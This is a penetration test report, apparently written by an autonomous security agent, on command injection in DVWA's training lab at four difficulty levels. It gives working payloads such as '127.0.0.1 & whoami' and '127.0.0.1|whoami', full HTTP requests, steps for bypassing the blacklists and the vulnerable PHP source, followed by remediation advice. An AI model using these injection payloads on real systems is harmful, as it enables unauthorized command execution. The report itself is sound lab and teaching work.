# Penetration Test Report — DVWA Command Injection, All Security Levels

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/command-injection/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner's Windows host at http://[REDACTED_INTERNAL_IP]/dvwa/
- Module tested: Vulnerability: Command Injection — /dvwa/vulnerabilities/exec/
- Difficulty levels tested: low, medium, high, impossible
- Authorization: owner-authorized engagement against the owner's own DVWA lab
- Traffic routing: all HTTP traffic was sent through Burp proxy as required
- Evidence method: Kali-generated HTTP proof plus browser-rendered screenshots saved under each difficulty's `evidence/` folder

## 2. Summary

The DVWA Command Injection module was tested across all four security levels.

Result by level:
- Low: critically vulnerable
- Medium: critically vulnerable
- High: critically vulnerable
- Impossible: resistant to the tested injection path

Plain-English summary:
- In the first three levels, the application takes user input from the page and places it into a system command.
- That means a visitor can make the server run extra commands, not just ping an address.
- Each level tries a different kind of protection, but low, medium, and high all fail for different reasons.
- The impossible level succeeds because it validates the input as a real IP address before it can reach command execution.

Overall conclusion:
- blacklist-style filtering is not a reliable defense for command injection
- the only trustworthy fix is to stop passing user-controlled input into a shell command

## 3. Methodology

This engagement followed a standard sequence:
1. Confirm authorization and scope
2. Run Kali MCP and Burp proxy pre-flight checks
3. Authenticate to DVWA and set the relevant security level
4. Review the live DVWA source code for the exact difficulty level
5. Test a normal input path
6. Submit exact command-injection payloads through the real application flow
7. Capture proof as:
   - browser screenshots
   - proxied HTTP Request/Response snippets
   - source-code excerpts from the live DVWA files
8. Write findings immediately into per-level findings logs and reports

## 4. Cross-level comparison

| Level | Protection approach | Outcome | Why it failed / held |
|---|---|---|---|
| Low | No meaningful protection | Vulnerable | Raw user input is concatenated directly into `shell_exec()` |
| Medium | Small blacklist (`&&`, `;`) | Vulnerable | The Windows separator `&` still works |
| High | Larger blacklist | Vulnerable | The filter misses a bare `|` without trailing space |
| Impossible | CSRF check + strict numeric IPv4 validation | Not exploitable in this test | Malicious shell syntax is rejected before it reaches execution |

## 5. Detailed findings by difficulty

### 5.1 Low — direct OS command injection (CRITICAL)

What happened:
The low-level code takes the value from the `ip` field and directly appends it to a `ping` command. On Windows, the `&` character starts another command, so the payload `127.0.0.1 & whoami` causes the server to execute `whoami` after `ping`.

Exact payload:
`127.0.0.1 & whoami`

Observed result:
`[REDACTED_HOST\REDACTED_USER]`

Screenshots:

![Low payload entered in the form](low/evidence/2026-08-18_F-002_payload_form.png)

![Low result showing command execution](low/evidence/2026-08-18_F-002_result.png)

Verbatim proving exchange:

HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=low
Content-Length: 37

ip=127.0.0.1+%26+whoami&Submit=Submit
```

HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:07:47 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>[REDACTED_HOST\REDACTED_USER]
</pre>
```

Step-by-step reproduction:
1. Log in to DVWA as `admin/password`.
2. Set the security level to `low`.
3. Open Vulnerability: Command Injection.
4. In the IP field enter: `127.0.0.1 & whoami`
5. Click Submit.
6. Observe that the page returns the extra output `[REDACTED_HOST\REDACTED_USER]`.

Vulnerable code:
```php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $target = $_REQUEST[ 'ip' ];
    if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
        $cmd = shell_exec( 'ping  ' . $target );
    }
    else {
        $cmd = shell_exec( 'ping  -c 4 ' . $target );
    }
    $html .= "<pre>{$cmd}</pre>";
}
```

Why it is vulnerable:
The application does not treat the input as data. It treats it as part of a shell command. That means special shell characters can change what the server does.

File/path reference:
- `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\low.php`

Impact:
- remote code execution in the web-server context
- system and account enumeration
- potential access to files or follow-on compromise

### 5.2 Medium — incomplete blacklist bypass (CRITICAL)

What changed:
The medium level tries to defend against injection by deleting only `&&` and `;`.

Why that still fails:
On Windows, a single `&` can still separate commands, so the defense blocks some attack syntax but leaves other working syntax behind.

Blocked control payload:
`127.0.0.1 && whoami`

Blocked control result:
`Bad parameter whoami.`

Successful bypass payload:
`127.0.0.1 & whoami`

Successful bypass result:
`[REDACTED_HOST\REDACTED_USER]`

Screenshots:

![Medium payload entered in the form](medium/evidence/2026-08-18_F-002_payload_form.png)

![Medium result showing command execution](medium/evidence/2026-08-18_F-002_result.png)

Verbatim proving exchanges:

Blocked control HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium
Content-Length: 39

ip=127.0.0.1+%26%26+whoami&Submit=Submit
```

Blocked control HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:07:47 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>Bad parameter whoami.</pre>
```

Successful bypass HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=medium
Content-Length: 37

ip=127.0.0.1+%26+whoami&Submit=Submit
```

Successful bypass HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:07:47 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>[REDACTED_HOST\REDACTED_USER]
</pre>
```

Step-by-step reproduction:
1. Set the security level to `medium`.
2. Submit `127.0.0.1 && whoami`.
3. Observe `Bad parameter whoami.`
4. Submit `127.0.0.1 & whoami`.
5. Observe `[REDACTED_HOST\REDACTED_USER]`.

Vulnerable code:
```php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $target = $_REQUEST[ 'ip' ];
    $substitutions = array(
        '&&' => '',
        ';'  => '',
    );
    $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
    if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
        $cmd = shell_exec( 'ping  ' . $target );
    }
    else {
        $cmd = shell_exec( 'ping  -c 4 ' . $target );
    }
    $html .= "<pre>{$cmd}</pre>";
}
```

Why it is vulnerable:
The application still executes user input in a shell. Removing only a few dangerous characters does not make that safe.

File/path reference:
- `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\medium.php`

Impact:
- remote code execution remains possible
- defense creates false confidence while still allowing compromise

### 5.3 High — stronger blacklist, still bypassable (CRITICAL)

What changed:
The high level uses a much larger blacklist, including `&`, `;`, `$`, backticks, and the exact string `| `.

Why that still fails:
The code removes `| ` with a trailing space, but not a bare `|` with no space. That leaves a working shell operator.

Exact payload:
`127.0.0.1|whoami`

Observed result:
`[REDACTED_HOST\REDACTED_USER]`

Screenshots:

![High payload entered in the form](high/evidence/2026-08-18_F-002_payload_form.png)

![High result showing command execution](high/evidence/2026-08-18_F-002_result.png)

Verbatim proving exchange:

HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=high
Content-Length: 35

ip=127.0.0.1%7Cwhoami&Submit=Submit
```

HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:19:52 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>[REDACTED_HOST\REDACTED_USER]
</pre>
```

Step-by-step reproduction:
1. Set the security level to `high`.
2. Submit `127.0.0.1|whoami`.
3. Observe `[REDACTED_HOST\REDACTED_USER]`.

Vulnerable code:
```php
$target = trim($_REQUEST[ 'ip' ]);
$substitutions = array(
    '||' => '',
    '&'  => '',
    ';'  => '',
    '| ' => '',
    '-'  => '',
    '$'  => '',
    '('  => '',
    ')'  => '',
    '`'  => '',
);
$target = str_replace( array_keys( $substitutions ), $substitutions, $target );
$cmd = shell_exec( 'ping  ' . $target );
```

Why it is vulnerable:
Even a larger blacklist is still just pattern matching. It does not fundamentally separate trusted commands from untrusted user input.

File/path reference:
- `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\high.php`

Impact:
- remote code execution remains possible
- stronger-looking filtering still fails to prevent compromise

### 5.4 Impossible — strict validation blocks the tested attack (INFO)

What changed:
The impossible level adds:
- CSRF token validation
- strict validation that the input must be exactly four numeric octets

Exact payload tested:
`127.0.0.1|whoami`

Observed result:
`ERROR: You have entered an invalid IP.`

Screenshots:

![Impossible payload entered in the form](impossible/evidence/2026-08-18_F-002_payload_form.png)

![Impossible result rejecting the payload](impossible/evidence/2026-08-18_F-002_result.png)

Verbatim proving exchange:

HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=impossible
Content-Length: 61

ip=127.0.0.1%7Cwhoami&Submit=Submit&user_token=[REDACTED]
```

HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:19:55 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>ERROR: You have entered an invalid IP.</pre>
```

Step-by-step reproduction:
1. Set the security level to `impossible`.
2. Open the page and keep the valid CSRF token supplied by the application.
3. Submit `127.0.0.1|whoami`.
4. Observe the invalid-IP error and the absence of command output.

Relevant code (defensive path):
```php
checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
$target = $_REQUEST[ 'ip' ];
$target = stripslashes( $target );
$octet = explode( ".", $target );
if( ( is_numeric( $octet[0] ) ) && ( is_numeric( $octet[1] ) ) &&
    ( is_numeric( $octet[2] ) ) && ( is_numeric( $octet[3] ) ) &&
    ( sizeof( $octet ) == 4 ) ) {
    $target = $octet[0] . '.' . $octet[1] . '.' . $octet[2] . '.' . $octet[3];
    $cmd = shell_exec( 'ping  ' . $target );
    $html .= "<pre>{$cmd}</pre>";
}
else {
    $html .= '<pre>ERROR: You have entered an invalid IP.</pre>';
}
```

Why it is not vulnerable in this test:
The malicious characters never pass validation, so they never reach the shell execution sink.

File/path reference:
- `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\impossible.php`

Impact:
- the tested command-injection vector is blocked
- this level acts as the secure reference implementation

## 6. Root cause across the vulnerable levels

The central design flaw is the same at low, medium, and high:
- user-controlled input is passed into a shell command
- the application tries to filter dangerous syntax instead of removing the dangerous design

That is why:
- low fails immediately
- medium fails after a simple separator change
- high fails after a slightly more creative separator change

The lesson is that blacklist filtering changes how the bug looks, but does not remove the bug itself.

## 7. Remediation plan

### Priority 1 — stop invoking the shell with user input
This is the most important fix. If the feature needs to test reachability, implement it without building shell commands from untrusted data.

### Priority 2 — validate the input as data, not as text to be cleaned up
If the field should contain an IP address, accept only valid IP address syntax. Reject anything else.

### Priority 3 — avoid blacklists as the main protection
Blacklists are incomplete by nature. Attackers can often find a separator or syntax variant you did not remove.

### Priority 4 — keep the stronger controls from the impossible level
Useful controls shown by the impossible implementation:
- strict numeric IPv4 validation
- request-integrity checking with CSRF protection

### Priority 5 — reduce damage if a bug survives
- run the web server with least privilege
- log suspicious input patterns
- monitor for shell metacharacters and impossible-looking IP values

## 8. Conclusion

A non-technical way to understand this issue is:
- the page asks the user for an address to ping
- but instead of treating that address as plain data, the application lets it influence a system command
- in three of the four levels, that means a malicious user can make the server do more than it was supposed to do
- only the impossible level properly checks that the input is really just an IP address before the command is ever run

In a real application, low, medium, and high would all represent serious security defects. The impossible level shows the direction of a proper fix.

## 9. Evidence index

Per-level reports:
- [low/report.md](low/report.md)
- [medium/report.md](medium/report.md)
- [high/report.md](high/report.md)
- [impossible/report.md](impossible/report.md)

Per-level findings logs:
- [low/findings.md](low/findings.md)
- [medium/findings.md](medium/findings.md)
- [high/findings.md](high/findings.md)
- [impossible/findings.md](impossible/findings.md)

Screenshots:
- low:
  - [low/evidence/2026-08-18_F-002_payload_form.png](low/evidence/2026-08-18_F-002_payload_form.png)
  - [low/evidence/2026-08-18_F-002_result.png](low/evidence/2026-08-18_F-002_result.png)
- medium:
  - [medium/evidence/2026-08-18_F-002_payload_form.png](medium/evidence/2026-08-18_F-002_payload_form.png)
  - [medium/evidence/2026-08-18_F-002_result.png](medium/evidence/2026-08-18_F-002_result.png)
- high:
  - [high/evidence/2026-08-18_F-002_payload_form.png](high/evidence/2026-08-18_F-002_payload_form.png)
  - [high/evidence/2026-08-18_F-002_result.png](high/evidence/2026-08-18_F-002_result.png)
- impossible:
  - [impossible/evidence/2026-08-18_F-002_payload_form.png](impossible/evidence/2026-08-18_F-002_payload_form.png)
  - [impossible/evidence/2026-08-18_F-002_result.png](impossible/evidence/2026-08-18_F-002_result.png)
